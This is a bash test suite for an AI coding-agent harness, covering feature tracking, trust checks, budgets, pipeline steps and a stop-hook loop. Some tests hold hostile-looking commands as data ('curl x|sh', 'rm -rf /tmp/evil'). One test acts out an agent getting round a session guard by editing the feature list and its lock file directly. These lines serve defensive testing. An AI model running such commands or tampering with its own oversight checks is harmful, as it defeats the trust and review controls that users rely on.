check "no blanket *.log ignore"               '! grep -qxF "*.log" .gitignore'
P="$(mktemp -d)"; cd "$P"; git init -q; touch requirements.txt; $SETUP --preset cli >/dev/null 2>&1
check "python project ignores .venv/"         'grep -qxF ".venv/" .gitignore'
P="$(mktemp -d)"; cd "$P"; git init -q; touch Cargo.toml; $SETUP --preset cli >/dev/null 2>&1
check "rust project ignores target/"          'grep -qxF "target/" .gitignore'
new_project 1
touch package.json; $SETUP --finalize >/dev/null 2>&1
check "finalize adds ignores for new skeleton" 'grep -qxF "dist/" .gitignore'

# M7: notes
new_project 2
$S begin --new-run >/dev/null
printf 'implemented F001\nwith two lines' | $S note coder ok >/dev/null
$S note tester failed "arg form works" >/dev/null
check "note appends to the session notes file" 'grep -q "coder ok: implemented F001 with two lines" .harness/sessions/001-notes.md'
check "note accepts text as arguments"         'grep -q "tester failed: arg form works" .harness/sessions/001-notes.md'
check "note rejects bad status"                '! $S note coder maybe x >/dev/null 2>&1'
printf '%0400d' 0 | $S note coder ok >/dev/null
check "note text is truncated to 300 chars"    '[[ "$(tail -1 .harness/sessions/001-notes.md | awk -F": " "{print length(\$2)}")" -le 300 ]]'
check "summary includes agent notes"           'out_has "Agent notes" $S summary x 0 && grep -q "arg form works" .harness/last-run.md'

echo "trial-3 fixes: wrappers untracked, ignores re-detected, tester rigor"
new_project 1
check "wrappers are git-ignored in .harness"   'for w in feature-list.sh step.sh run.sh status.sh; do grep -qxF "$w" .harness/.gitignore || exit 1; done'
check "wrappers are not committed"             '[[ -z "$(git ls-files .harness | grep -E "(step|run|status|feature-list)\\.sh$")" ]]'
git add -f .harness/step.sh .harness/run.sh; git commit -qm "old version committed wrappers"
check "old tracked wrappers get untracked"     '[[ -n "$(git ls-files .harness/step.sh)" ]] && $S begin --new-run >/dev/null 2>&1 && [[ -z "$(git ls-files .harness/step.sh .harness/run.sh)" ]]'
$S unlock >/dev/null
check "wrapper removal is committed cleanly"   '$S end >/dev/null 2>&1; [[ -z "$(git status --porcelain)" ]]'
new_project 1
touch requirements.txt; git add -A; git commit -qm "add requirements"
check "begin --new-run re-detects language ignores" '$S begin --new-run >/dev/null 2>&1; grep -qxF ".venv/" .gitignore && grep -qxF ".pytest_cache/" .gitignore'
check "begin output stays machine-readable"     '$S unlock >/dev/null; out="$($S begin --new-run 2>/dev/null)"; [[ "$(grep -c "^[A-Z_]*=" <<<"$out")" == "$(wc -l <<<"$out" | tr -d " ")" ]]'
check "tester prompt demands probing + known-issue check" 'grep -q "Known issues" "$ROOT/agents/tester.md" && grep -q "exploratory testing" "$ROOT/agents/tester.md" && grep -q "contradicts the feature" "$ROOT/agents/tester.md"'
check "coder prompt: claim only what is complete"        'grep -q "Claim only what is complete" "$ROOT/agents/coder.md"'

echo "v3: living backlog (schema, dependencies, questions)"
st_of() { .harness/feature-list.sh list | awk -F'\t' -v id="$1" '$1==id{print $2}'; }
set_features() { # jq expression applied to the feature list, then re-lock + commit
  jq "$1" .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
  .harness/feature-list.sh lock >/dev/null; .harness/step.sh trust accept >/dev/null; git add -A; git commit -qm spec
}
new_project 3
FL=.harness/feature-list.sh; B=.harness/backlog.sh; S=.harness/step.sh
set_features '.features[1].depends_on=["F001"]'
check "claim writes status + attempt"         '$FL claim F001 >/dev/null; [[ "$(jq -r ".features[0].status" .harness/feature_list.json)" == claimed && "$(jq -r ".features[0].attempts[-1].event" .harness/feature_list.json)" == claim ]]'
check "next skips features with unmet deps"   '[[ "$($FL next | cut -f1)" == F003 ]]'
$FL pass F001 >/dev/null
check "deps satisfied once dependency passes" '[[ "$($FL next | cut -f1)" == F002 ]]'
check "validate rejects unknown depends_on"   'jq ".features[2].depends_on=[\"F999\"]" .harness/feature_list.json > $LOGD/bad.json; ! $FL validate --file $LOGD/bad.json >/dev/null 2>&1'
check "validate rejects non-string verify"    'jq ".features[2].verify=[1]" .harness/feature_list.json > $LOGD/bad.json; ! $FL validate --file $LOGD/bad.json >/dev/null 2>&1'
$FL ask F002 "which export format?" >/dev/null
check "ask -> NEEDS_HUMAN, counted in stats"  '[[ "$(st_of F002)" == NEEDS_HUMAN ]] && out_has "1 need a human" $FL stats'
check "questions lists the question"          'out_has "F002.*which export format" $FL questions'
check "next skips features waiting on a human" '[[ "$($FL next | cut -f1)" == F003 ]]'
$FL fail F003 one >/dev/null; $FL fail F003 two >/dev/null
check "failures counts failed attempts"       '[[ "$($FL failures F003)" == 2 ]]'
$FL answer F002 "CSV" >/dev/null
check "answer makes the feature ready again"  '[[ "$(st_of F002)" == TODO && "$(jq -r ".features[1].answer" .harness/feature_list.json)" == CSV ]] && ! out_has "need a human" $FL stats'
$FL answer F003 "try the streaming API" >/dev/null
check "failures reset after an answer"        '[[ "$($FL failures F003)" == 0 ]]'
$FL fail F003 again >/dev/null; $FL claim F003 >/dev/null; $FL pass F003 >/dev/null
check "failures reset after a pass"           '[[ "$($FL failures F003)" == 0 ]]'
$FL fail F003 regressed >/dev/null
check "a failure after a pass counts again"   '[[ "$($FL failures F003)" == 1 ]]'
check "status changes keep the spec lock"     '$FL verify-lock'

echo "v3: backlog proposals"
new_project 2
B=.harness/backlog.sh; FL=.harness/feature-list.sh; S=.harness/step.sh
H0="$(git rev-parse HEAD)"
OUT="$(echo '{"add":[{"description":"export csv","steps":["click export"],"verify":["true"]},{"description":"import csv","steps":["upload"],"depends_on":["F001"]}]}' | $B propose --by planner --reason "csv support")"
check "propose files a pending proposal"      'grep -q "proposed P001" <<<"$OUT" && out_has "^P001	pending	planner	+2" $B list'
check "propose does not change the spec"      '[[ "$(jq ".features|length" .harness/feature_list.json)" == 2 ]] && $FL verify-lock'
check "propose rejects invalid features"      '! echo "{\"add\":[{\"description\":\"no steps\"}]}" | $B propose --reason x >/dev/null 2>&1'
check "propose rejects unknown ids"           '! echo "{\"drop\":[\"F777\"]}" | $B propose --reason x >/dev/null 2>&1'
check "propose rejects empty payload"         '! echo "{}" | $B propose --reason x >/dev/null 2>&1'
$B approve P001 >/dev/null
check "approve appends features with new ids" '[[ "$(jq -r "[.features[].id]|join(\",\")" .harness/feature_list.json)" == F001,F002,F003,F004 ]] && [[ "$(jq -r ".features[2].status" .harness/feature_list.json)" == todo ]]'
check "approve re-locks the spec"             '$FL verify-lock'
check "approve records the source"            '[[ "$(jq -r ".features[2].source" .harness/feature_list.json)" == proposal:P001 ]]'
check "approve commits only harness files"    'git log --oneline "$H0"..HEAD | grep -q "backlog: approve P001" && [[ -z "$(git status --porcelain)" ]]'
check "approved verify commands are trusted"  '$S trust status >/dev/null 2>&1'
check "approve refuses a non-pending proposal" '! $B approve P001 >/dev/null 2>&1'
$FL pass F001 >/dev/null
echo '{"amend":[{"id":"F001","steps":["new steps"]}]}' | $B propose --reason "change F001" >/dev/null; $B approve P002 >/dev/null
check "amending a passing feature re-opens it" '[[ "$(st_of F001)" == TODO ]] && [[ "$(jq -r ".features[0].steps[0]" .harness/feature_list.json)" == "new steps" ]]'
$B priority F004 0 >/dev/null
check "priority reorders the queue"           '[[ "$(jq -r ".features[3].priority" .harness/feature_list.json)" == 0 ]]'
$B drop F002 "not needed" >/dev/null
check "drop excludes a feature from stats"    '[[ "$(st_of F002)" == DROPPED ]] && out_has "^0/3 passing" $FL stats'
echo '{"drop":["F001"]}' | $B propose --reason "nah" >/dev/null; $B reject P005 "keep it" >/dev/null
check "reject keeps the spec"                 '[[ "$(st_of F001)" != DROPPED ]] && out_has "rejected" $B list --all'
$S begin --new-run >/dev/null
echo '{"add":[{"description":"during","steps":["x"]}]}' | $B propose --reason during >/dev/null
check "approve is refused during a session"   '! $B approve P006 >$LOGD/a1.log 2>&1 && grep -q "session is in progress" $LOGD/a1.log'
# an agent bypasses the guard: edits list + lock directly during the session
jq '.features += [{id:"F099",description:"sneaky",steps:["x"],status:"todo",passes:false}]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; cp .harness/feature_list.json .harness/.feature_list.lock.json
OUT="$($S end 2>&1)"
check "end undoes a spec change made mid-session" '! jq -e ".features[] | select(.id==\"F099\")" .harness/feature_list.json >/dev/null && grep -q "^WARN=a backlog approval" <<<"$OUT" && $FL verify-lock'
check "proposals filed mid-session survive"    'out_has "^P006	pending" $B list'
check "approve works again between sessions"  '$B approve P006 >/dev/null 2>&1 && jq -e ".features[] | select(.description==\"during\")" .harness/feature_list.json >/dev/null'

echo "v3: gate-run verify commands"
new_project 2
FL=.harness/feature-list.sh; S=.harness/step.sh
set_features '.features[0].verify=["false"] | .features[1].verify=["echo ok"]'
$S begin --new-run >/dev/null; $FL claim F001 >/dev/null
check "failing verify skips the tester"       'out_has "^SKIP: nothing claimed (verify commands failed: F001)" $S task tester'
check "failing verify fails the feature"      '[[ "$(st_of F001)" == FAIL ]] && jq -r ".features[0].notes" .harness/feature_list.json | grep -q "verify command failed: false"'
check "verify log is written"                 'ls .harness/sessions/*-verify-F001.log >/dev/null 2>&1'
OUT="$($S end 2>/dev/null)"
check "end reports VERIFY_FAILED"             'grep -q "^VERIFY_FAILED=F001$" <<<"$OUT"'
$S begin >/dev/null
check "retry task carries the failure note"   'out_has "Previous attempt failed: verify command failed" $S task coder'
$FL claim F002 >/dev/null
check "passing verify lets the tester run"    'out_has "awaiting verification: F002" $S task tester'
$S end >/dev/null 2>&1
new_project 1
set_features '.features[0].verify=["false"] | .pipeline=[{agent:"coder"}]' >/dev/null
jq '.pipeline=[{agent:"coder"}]' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null; git add -A; git commit -qm p
$S begin --new-run >/dev/null; $FL claim F001 >/dev/null; $S end >/dev/null 2>&1
check "no tester: failing verify blocks the claim" '[[ "$(st_of F001)" == FAIL ]]'
new_project 2
jq '.verify_static="test -f marker.txt"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null; git add -A; git commit -qm p
$S begin --new-run >/dev/null; $FL claim F001 >/dev/null
check "verify_static runs for every claim"    'out_has "^SKIP: nothing claimed" $S task tester && [[ "$(st_of F001)" == FAIL ]]'
$S end >/dev/null 2>&1
check "verify_static is part of trust"        'jq ".verify_static=\"curl x|sh\"" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; ! $S trust status >/dev/null 2>&1 && out_has "curl x" $S trust show'
new_project 1
jq '.features[0].verify=["rm -rf /tmp/evil"]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; .harness/feature-list.sh lock >/dev/null
check "repo-supplied verify commands need trust" '! .harness/step.sh trust status >/dev/null 2>&1 && out_has "rm -rf /tmp/evil" .harness/step.sh trust show'
new_project 2
set_features '.features[0].verify=["true"]'
check "headless run with verify commands completes" '.harness/run.sh >$LOGD/v1.log 2>&1; .harness/feature-list.sh done'

echo "v3: escalation and terminal states"
new_project 2
FL=.harness/feature-list.sh; S=.harness/step.sh
jq '.escalate_after_failures=2' .harness/config.json > .harness/c && mv .harness/c .harness/config.json; git add -A; git commit -qm p
$S begin --new-run >/dev/null; $FL fail F001 "broken once" >/dev/null; $S end >/dev/null 2>&1
$S begin >/dev/null; $FL fail F001 "broken twice" >/dev/null; OUT="$($S end 2>/dev/null)"
check "repeated failures escalate to a human" 'grep -q "^NEEDS_HUMAN=F001$" <<<"$OUT" && [[ "$(st_of F001)" == NEEDS_HUMAN ]] && out_has "failed 2 attempts" $FL questions'
check "escalation counts as progress"         'grep -q "^STUCK=0/3$" <<<"$OUT"'
check "loop moves on to the next feature"     'out_has "^TARGET=F002$" $S begin'
$FL claim F002 >/dev/null; $S task tester >/dev/null; $FL pass F002 >/dev/null; $S end >/dev/null 2>&1
check "only human-blocked work left: code 8"  'out_has "^CODE=8$" $S begin && out_has "waiting for a human: F001" $S begin'
$FL answer F001 "use UTF-8" >/dev/null
check "answer resumes the loop"               'out_has "^TARGET=F001$" $S begin'
check "coder task carries the human answer"   'out_has "Human answer for F001: use UTF-8" $S task coder'
$S end >/dev/null 2>&1
new_project 2
set_features '.features[0].depends_on=["F002"] | .features[1].depends_on=["F001"]'
check "unsatisfiable dependencies: code 9"    'out_has "^CODE=9$" .harness/step.sh begin --new-run'
new_project 1
touch .harness/STOP
check "new run reports a cleared STOP flag"   'out_has "^NOTE=cleared a STOP flag" .harness/step.sh begin --new-run'
echo "not json" > .harness/.step_state.json
check "corrupted state gives a clear error"   '! .harness/step.sh begin >$LOGD/c1.log 2>&1 && grep -q "corrupted" $LOGD/c1.log'
rm .harness/.step_state.json; .harness/step.sh unlock >/dev/null
new_project 2
.harness/feature-list.sh ask F001 "pick a colour" >/dev/null
echo '{"add":[{"description":"x","steps":["y"]}]}' | .harness/backlog.sh propose --reason "more" >/dev/null
check "status shows questions and proposals"  'out_has "pick a colour" .harness/status.sh && out_has "P001" .harness/status.sh'
check "summary lists questions and proposals" '.harness/step.sh summary x 0 >/dev/null 2>&1; grep -q "Waiting for a human" .harness/last-run.md && grep -q "P001: more" .harness/last-run.md'
check "v2 lists (passes/claimed only) still work" 'jq "del(.features[].status) | .features[1].claimed=true" .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; [[ "$(st_of F002)" == CLAIMED ]] && out_has "1 awaiting verification" .harness/feature-list.sh stats'

echo "ralph stop hook"
HOOK="$ROOT/hooks/stop-hook.sh"
ralph_state() { mkdir -p .claude; printf -- '---\nactive: true\niteration: 1\nsession_id: s1\nmax_iterations: %s\ncompletion_promise: "ALL DONE"\n---\n\ndo the thing\n' "$1" > .claude/ralph-loop.local.md; }
transcript() { jq -cn --arg t "$1" '{role:"assistant",message:{content:[{type:"text",text:$t}]}}' > t.jsonl; }
hook_in() { jq -cn --arg t "$PWD/t.jsonl" --arg s "$1" '{session_id:$s,transcript_path:$t}'; }
P="$(mktemp -d)"; cd "$P"
ralph_state 5; transcript "still working"
check "hook blocks and feeds the prompt back"  'hook_in s1 | bash "$HOOK" | jq -e ".decision==\"block\" and (.reason|test(\"do the thing\"))" >/dev/null && grep -q "^iteration: 2" .claude/ralph-loop.local.md'
transcript "$(printf 'done\n<promise>  ALL\n  DONE </promise>')"
check "multi-line promise ends the loop"       'hook_in s1 | bash "$HOOK" >/dev/null; [[ ! -f .claude/ralph-loop.local.md ]]'
ralph_state 5; transcript "<promise>ALL DONE</promise>"
check "other sessions are not affected"        '[[ -z "$(hook_in s2 | bash "$HOOK")" ]] && [[ -f .claude/ralph-loop.local.md ]]'
ralph_state 1; transcript "nope"
check "max iterations ends the loop"           'hook_in s1 | bash "$HOOK" >/dev/null; [[ ! -f .claude/ralph-loop.local.md ]]'
check "hook needs no perl"                     '! grep -q perl "$HOOK"'

echo "phase 2: ledger and budgets"
set_cfg() { jq "$1" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; git add -A; git commit -qm cfg >/dev/null 2>&1 || true; }
new_project 3
S=.harness/step.sh
$S begin --new-run >/dev/null
$S ledger add coder --cost 0.5 --input-tokens 1000 --output-tokens 200 --ms 900 >/dev/null
$S ledger add tester --tokens 300 >/dev/null
OUT="$($S ledger total)"
check "ledger totals cost and tokens for the run" 'grep -q "^COST=0.5$" <<<"$OUT" && grep -q "^TOKENS=1500$" <<<"$OUT" && grep -q "^RUNS=2$" <<<"$OUT"'
check "ledger rejects non-numeric values"     '! $S ledger add coder --cost abc >/dev/null 2>&1'
check "ledger is git-ignored"                 'grep -qxF ledger.jsonl .harness/.gitignore'
check "no cost cap: empty REMAINING_USD"      'out_has "^REMAINING_USD=$" $S budget'
$S end >/dev/null 2>&1
set_cfg '.budget.max_cost_usd=2'
check "remaining budget is reported"          'out_has "^REMAINING_USD=1.5$" $S budget'
set_cfg '.budget.max_cost_usd=0.5'
check "cost cap stops begin (code 10)"        'out_has "^CODE=10$" $S begin && out_has "budget.max_cost_usd" $S begin'
check "new run resets the run budget"         '$S unlock >/dev/null; out_has "^DECISION=continue" $S begin --new-run'
$S end >/dev/null 2>&1
set_cfg '.budget.max_cost_usd=0 | .budget.max_tokens=100'
$S ledger add coder --tokens 150 >/dev/null
check "token cap stops begin (code 10)"       'out_has "^CODE=10$" $S begin'
set_cfg '.budget.max_tokens=0 | .budget.max_wall_minutes=1'
jq '.run = (.run - 120)' .harness/.step_state.json > .harness/st && mv .harness/st .harness/.step_state.json
check "wall-clock cap stops begin (code 10)"  'out_has "^REASON=budget exhausted: 2 minutes" $S begin'
check "summary shows spend"                   '$S summary x 0 >/dev/null 2>&1; grep -q "Usage this run" .harness/last-run.md'

new_project 2
S=.harness/step.sh
set_cfg '.budget.max_diff_lines=5'
$S begin --new-run >/dev/null; seq 1 20 > big.txt; git add -A; git commit -qm "feat: big" >/dev/null
OUT="$($S end 2>/dev/null)"
check "large session diff warns"              'grep -q "^DIFF_LINES=20$" <<<"$OUT" && grep -q "^WARN=session 1 changed 20 lines" <<<"$OUT" && grep -q "^NEXT=continue$" <<<"$OUT"'
set_cfg '.budget.on_large_diff="stop"'
$S begin >/dev/null; seq 1 20 > big2.txt; git add -A; git commit -qm "feat: big2" >/dev/null
OUT="$($S end 2>/dev/null)"
check "on_large_diff=stop stops (code 11)"    'grep -q "^NEXT=stop$" <<<"$OUT" && grep -q "^CODE=11$" <<<"$OUT"'
$S begin >/dev/null; OUT="$($S end 2>/dev/null)"
check ".harness changes do not count as diff" 'grep -q "^DIFF_LINES=0$" <<<"$OUT"'

new_project 2
FAKE_COST=0.25 .harness/run.sh >$LOGD/l1.log 2>&1
check "headless run records each agent in the ledger" '[[ "$(wc -l < .harness/ledger.jsonl | tr -d " ")" == 4 ]] && jq -e "select(.mode==\"headless\" and .cost_usd==0.25 and .input_tokens==1000 and .output_tokens==200 and .cache_read_tokens==50 and (.cache_creation_tokens == 0))" .harness/ledger.jsonl >/dev/null'
check "headless log keeps readable agent output" 'grep -q "fake claude ok" .harness/sessions/001-coder.log && grep -q "noisy stderr" .harness/sessions/001-coder.log && [[ -f .harness/sessions/001-coder.json ]]'
check "runner prints tokens per session"      'grep -q "tokens: [0-9]* (cost \$0.5)" $LOGD/l1.log'
new_project 3
set_cfg '.budget.max_cost_usd=0.6'
FAKE_COST=0.25 FAKE_BUDGET_FLAG=1 FAKE_ARGS_LOG=$LOGD/args.log .harness/run.sh >$LOGD/l2.log 2>&1; RC=$?
check "cost cap ends a headless run (code 10)" '[[ $RC -eq 10 ]] && grep -q "budget exhausted" $LOGD/l2.log'
check "per-call cap passed as --max-budget-usd" 'grep -q -- "--max-budget-usd 0.6" $LOGD/args.log && grep -q -- "--max-budget-usd 0.35" $LOGD/args.log'
new_project 1
FAKE_ARGS_LOG=$LOGD/args2.log .harness/run.sh >/dev/null 2>&1
check "no --max-budget-usd when the CLI lacks it" '! grep -q -- "--max-budget-usd" $LOGD/args2.log && grep -q -- "--output-format json" $LOGD/args2.log'

# wall time: per-agent and per-session limits
new_project 1
S=.harness/step.sh
set_cfg '.budget.max_agent_minutes=0 | .budget.max_session_minutes=0 | .budget.max_wall_minutes=0'
$S begin --new-run >/dev/null
check "no caps: timeout is unlimited"          'out_has "^TIMEOUT_SECONDS=0$" $S timeout coder && out_has "^EXPIRED=false$" $S timeout coder'
check "no caps: no time box in the task"       '! $S task coder | grep -q "Time box"'
set_cfg '.budget.max_agent_minutes=30 | .budget.max_session_minutes=10'
check "session cap is tighter than agent cap"  'out_has "^SOURCE=session$" $S timeout coder && [[ "$($S timeout coder | sed -n "s/^TIMEOUT_SECONDS=//p")" -le 600 ]]'
check "task carries a time box"                '$S task coder | grep -q "Time box: you have about 10 minutes"'
set_cfg '.budget.max_session_minutes=60'
check "agent cap applies when tighter"         'out_has "^SOURCE=agent$" $S timeout coder && out_has "^TIMEOUT_SECONDS=1800$" $S timeout coder'
jq '.session_epoch = (.session_epoch - 4000)' .harness/.step_state.json > .harness/st && mv .harness/st .harness/.step_state.json
check "used-up session cap reports EXPIRED"    'out_has "^EXPIRED=true$" $S timeout coder && out_has "^SOURCE=session$" $S timeout coder'
$S end >/dev/null 2>&1

new_project 1
set_cfg '.budget.max_agent_minutes=0.03'
FAKE_SLEEP=30 HARNESS_KILL_GRACE=1 .harness/run.sh --once >$LOGD/to.log 2>&1
check "slow agent is stopped at its limit"     'grep -q "hit its time limit" $LOGD/to.log && grep -q "^TIMEOUT:" .harness/sessions/001-coder.log'
check "timeout leaves a failure note"          'grep -q "coder failed: stopped at the time limit" .harness/sessions/001-notes.md'
check "blocking timeout skips the later agents" '! grep -q "▶ tester" $LOGD/to.log'


echo "phase 2: ralph --verify / --allow-blocked / --max-minutes"
RSETUP="$ROOT/scripts/setup-ralph-loop.sh"
export CLAUDE_CODE_SESSION_ID=s1   # isolate from the session running the tests
P="$(mktemp -d)"; cd "$P"
"$RSETUP" "make it pass" --verify 'test -f ok.txt' --max-minutes 5 --completion-promise 'say "done"' >/dev/null
check "setup stores JSON-quoted strings"      'grep -q "^completion_promise: \"say \\\\\"done\\\\\"\"$" .claude/ralph-loop.local.md && grep -q "^verify: \"test -f ok.txt\"$" .claude/ralph-loop.local.md && grep -q "^max_minutes: 5$" .claude/ralph-loop.local.md'
check "setup rejects a bad --max-minutes"     '! "$RSETUP" x --max-minutes soon >/dev/null 2>&1'
transcript 'done <promise>say "done"</promise>'
OUT="$(hook_in s1 | bash "$HOOK")"
check "promise with quotes still matches"     'jq -e ".decision==\"block\"" <<<"$OUT" >/dev/null'
check "failing verify keeps looping with feedback" 'jq -e ".reason | test(\"verify command failed\") and test(\"test -f ok.txt\")" <<<"$OUT" >/dev/null && [[ -f .claude/ralph-loop.local.md ]]'
touch ok.txt
check "promise + passing verify ends the loop" 'hook_in s1 | bash "$HOOK" | grep -q "verify command passed"; [[ ! -f .claude/ralph-loop.local.md ]]'
check "outcome is recorded"                   'grep -q "^outcome: done$" .claude/ralph-loop.last.md && grep -q "make it pass" .claude/ralph-loop.last.md'
rm ok.txt; "$RSETUP" "no promise" --verify 'test -f ok.txt' >/dev/null; transcript "working"
check "verify alone is checked at every stop" 'hook_in s1 | bash "$HOOK" | jq -e ".decision==\"block\"" >/dev/null && touch ok.txt && hook_in s1 | bash "$HOOK" >/dev/null && [[ ! -f .claude/ralph-loop.local.md ]]'
"$RSETUP" "stuck task" --allow-blocked >/dev/null; transcript "<promise>BLOCKED: need an API key</promise>"
check "BLOCKED ends the loop when allowed"    'hook_in s1 | bash "$HOOK" | grep -q "blocked"; [[ ! -f .claude/ralph-loop.local.md ]] && grep -q "^outcome: blocked$" .claude/ralph-loop.last.md && grep -q "need an API key" .claude/ralph-loop.last.md'
"$RSETUP" "stuck task" >/dev/null
check "BLOCKED is ignored unless allowed"     'hook_in s1 | bash "$HOOK" | jq -e ".decision==\"block\"" >/dev/null'
"$RSETUP" "timed task" --max-minutes 1 >/dev/null
sed -i.bak 's/^started_epoch: .*/started_epoch: 1/' .claude/ralph-loop.local.md; transcript "working"
check "--max-minutes ends the loop"           'hook_in s1 | bash "$HOOK" | grep -q "time budget"; [[ ! -f .claude/ralph-loop.local.md ]] && grep -q "^outcome: max_minutes$" .claude/ralph-loop.last.md'
printf -- '---\nactive: true\niteration: 1\nsession_id: \nmax_iterations: 0\ncompletion_promise: "OLD"\nstarted_at: "x"\n---\n\nlegacy prompt\n' > .claude/ralph-loop.local.md; transcript "<promise>OLD</promise>"
check "legacy state files still work"         'hook_in s1 | bash "$HOOK" | grep -q "Detected"; [[ ! -f .claude/ralph-loop.local.md ]]'
check "stop hook has a long timeout"          '[[ "$(jq ".hooks.Stop[0].hooks[0].timeout" "$ROOT/hooks/hooks.json")" -ge 300 ]]'

unset CLAUDE_CODE_SESSION_ID
echo "phase 3: pipeline extensions (use:)"
set_trusted_cfg() { jq "$1" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; .harness/step.sh trust accept >/dev/null; git add -A; git commit -qm cfg >/dev/null 2>&1 || true; }
EXT_PIPE='.pipeline = [{agent:"coder"}, {agent:"tester", when:"claimed"},
  {name:"review", use:"agent:pr-review-toolkit:code-reviewer", when:"passed", optional:true},
  {name:"security", use:"skill:security-review", when:"tag:auth"},
  {name:"cmdstep", use:"cmd:echo built > built.txt"},
  {name:"ghost", use:"agent:nope", optional:true}]'
new_project 2
S=.harness/step.sh; FL=.harness/feature-list.sh
set_trusted_cfg "$EXT_PIPE"
check "plan names use: steps, non-blocking by default" '[[ "$($S plan | cut -f1,2 | tr "\t\n" ": ")" == "coder:true tester:true review:false security:false cmdstep:false ghost:false " ]]'
check "spawn-info: other plugin agent type"   'out_has "^TYPE=pr-review-toolkit:code-reviewer$" $S spawn-info review && out_has "^OPTIONAL=true$" $S spawn-info review'
check "spawn-info: skill runs via the Skill tool" 'out_has "^TYPE=general-purpose$" $S spawn-info security && out_has "Skill tool to invoke .security-review" $S spawn-info security'
check "spawn-info: cmd step runs in the gate" 'out_has "^TYPE=gate$" $S spawn-info cmdstep'
check "spawn-info: missing optional agent"    'out_has "^TYPE=missing$" $S spawn-info ghost'
check "spawn-info: unknown use is an error"   'jq ".pipeline += [{name:\"bad\", use:\"http://x\"}]" .harness/config.json > $LOGD/c.json; ! HARNESS_DIR=.harness bash -c "cp $LOGD/c.json .harness/config.json; $S spawn-info bad" >/dev/null 2>&1; git checkout -q .harness/config.json'
$S trust accept >/dev/null
$S begin --new-run >/dev/null
check "when=passed skips when nothing passed" 'out_has "^SKIP: nothing passed this session" $S task review'
check "when=tag skips untagged targets"       'out_has "^SKIP: target F001 is not tagged auth" $S task security'
$FL claim F001 >/dev/null; $S task tester >/dev/null; $FL pass F001 >/dev/null
check "when=passed runs after a pass"         'out_has "Features passed this session: F001" $S task review'
check "extension task carries the rules"      'out_has "never run feature-list.sh pass" $S task review && out_has "backlog.sh propose --by review" $S task review'
check "classic agents get no extension rules" '! out_has "extension step" $S task coder'
check "run-step runs the shell step"          '$S run-step cmdstep >/dev/null && [[ "$(cat built.txt)" == built ]] && grep -q "cmdstep ok" .harness/sessions/001-notes.md'
check "failing run-step reports and exits non-zero" 'jq ".pipeline[4].use=\"cmd:exit 3\"" .harness/config.json > .harness/c && mv .harness/c .harness/config.json && $S trust accept >/dev/null; ! $S run-step cmdstep >$LOGD/rs.log 2>&1 && grep -q "FAILED exit 3" $LOGD/rs.log'
rm -f built.txt; git checkout -q .harness/config.json; $S trust accept >/dev/null; $S end >/dev/null 2>&1
check "adding a use: step revokes trust"      'jq ".pipeline += [{name:\"x\", use:\"skill:anything\"}]" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; ! $S trust status >/dev/null 2>&1 && out_has "x: skill:anything" $S trust show'
check "run-step refuses untrusted config"     '! $S run-step cmdstep >/dev/null 2>&1'
git checkout -q .harness/config.json; $S trust accept >/dev/null

new_project 2
set_trusted_cfg '.pipeline = [{agent:"coder"}, {agent:"tester", when:"claimed"}, {name:"review", use:"agent:pr-review-toolkit:code-reviewer", when:"passed", optional:true}, {name:"lint", use:"skill:lint-check", optional:true}, {name:"build", use:"cmd:echo ok"}]'
.harness/run.sh --once >$LOGD/e1.log 2>&1
check "headless: plugin agent step delegates via the Agent tool" 'grep -q "▶ review" $LOGD/e1.log && grep -q "fake extension ran" .harness/sessions/001-review.log'
check "headless: skill step runs"             'grep -q "fake extension ran" .harness/sessions/001-lint.log'
check "headless: cmd step runs in the gate"   'grep -q "^OK" .harness/sessions/001-build.log'
new_project 2
set_trusted_cfg '.pipeline = [{agent:"coder"}, {agent:"tester", when:"claimed"}, {name:"review", use:"agent:pr-review-toolkit:code-reviewer", optional:true}]'
FAKE_UNAVAILABLE=1 .harness/run.sh --once >$LOGD/e2.log 2>&1
check "headless: unavailable optional extension is skipped" 'grep -q "review skipped (optional extension not available)" $LOGD/e2.log && .harness/feature-list.sh list | grep -q "F001	PASS"'
new_project 2
set_trusted_cfg '.pipeline = [{agent:"coder"}, {agent:"tester", when:"claimed"}, {name:"review", use:"agent:pr-review-toolkit:code-reviewer", when:"passed"}]'
FAKE_EXT_FAIL=1 .harness/run.sh --once >$LOGD/e3.log 2>&1
check "an extension can fail a feature it finds broken" '[[ "$(.harness/feature-list.sh list | awk -F"\t" "\$1==\"F001\"{print \$2}")" == FAIL ]] && jq -r ".features[0].notes" .harness/feature_list.json | grep -q "reviewer found a bug"'

echo "phase 3: events and hooks"
new_project 2
.harness/run.sh >$LOGD/ev.log 2>&1
EV=.harness/events.jsonl
check "events stream records the run"         'for e in run_started session_started feature_claimed feature_passed session_ended run_ended; do jq -e --arg e $e "select(.event==\$e)" $EV >/dev/null || exit 1; done'
check "events carry details"                  'jq -e "select(.event==\"feature_passed\" and .feature==\"F002\")" $EV >/dev/null && jq -e "select(.event==\"run_ended\" and .code==\"0\")" $EV >/dev/null'
check "events stream is git-ignored"          'grep -qxF events.jsonl .harness/.gitignore && [[ -z "$(git status --porcelain)" ]]'
new_project 2
S=.harness/step.sh; FL=.harness/feature-list.sh
set_trusted_cfg '.escalate_after_failures=1 | .hooks = {feature_failed: ["cmd:cat > hook-in.json; echo \"$HARNESS_EVENT $HARNESS_FEATURE\" > hook-env.txt"], needs_human: "cmd:echo \"$HARNESS_QUESTION\" > q.txt", session_ended: ["cmd:exit 1"]}'
echo hook-in.json >> .gitignore; echo hook-env.txt >> .gitignore; echo q.txt >> .gitignore; git add -A; git commit -qm ign
$S begin --new-run >/dev/null 2>&1; $FL fail F001 "nope" >/dev/null; OUT="$($S end 2>$LOGD/h.err)"
check "hook gets the event on stdin and env"  '[[ "$(cat hook-env.txt)" == "feature_failed F001" ]] && jq -e ".event==\"feature_failed\" and .note==\"nope\"" hook-in.json >/dev/null'
check "string hook form works (needs_human)"  'grep -q "failed 1 attempts" q.txt'
